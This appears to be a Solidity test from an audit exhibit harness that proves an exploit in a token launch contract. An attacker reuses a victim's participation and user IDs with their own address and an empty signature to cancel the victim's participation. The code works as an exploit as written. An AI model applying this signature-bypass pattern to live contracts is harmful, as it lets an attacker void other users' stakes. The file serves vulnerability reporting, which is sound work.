// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_378_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Setup: victim user1 participates in an active launch group
        _setupLaunchGroup();
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);

        // Attacker crafts a cancel request reusing victim's userId/participationId
        // but supplying attacker's own userAddress, with an empty signature.
        address attacker = address(0xA11CE);
        _attacker(attacker);

        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: bytes32(uint256(1)),
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });

        vm.prank(attacker);
        bool ok = _bypass(
            "cancel other user's participation without signature",
            address(launch),
            abi.encodeCall(Launch.cancelParticipation, (req, ""))
        );
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertEq(info.tokenAmount, 0, "victim participation not canceled");
    }
}
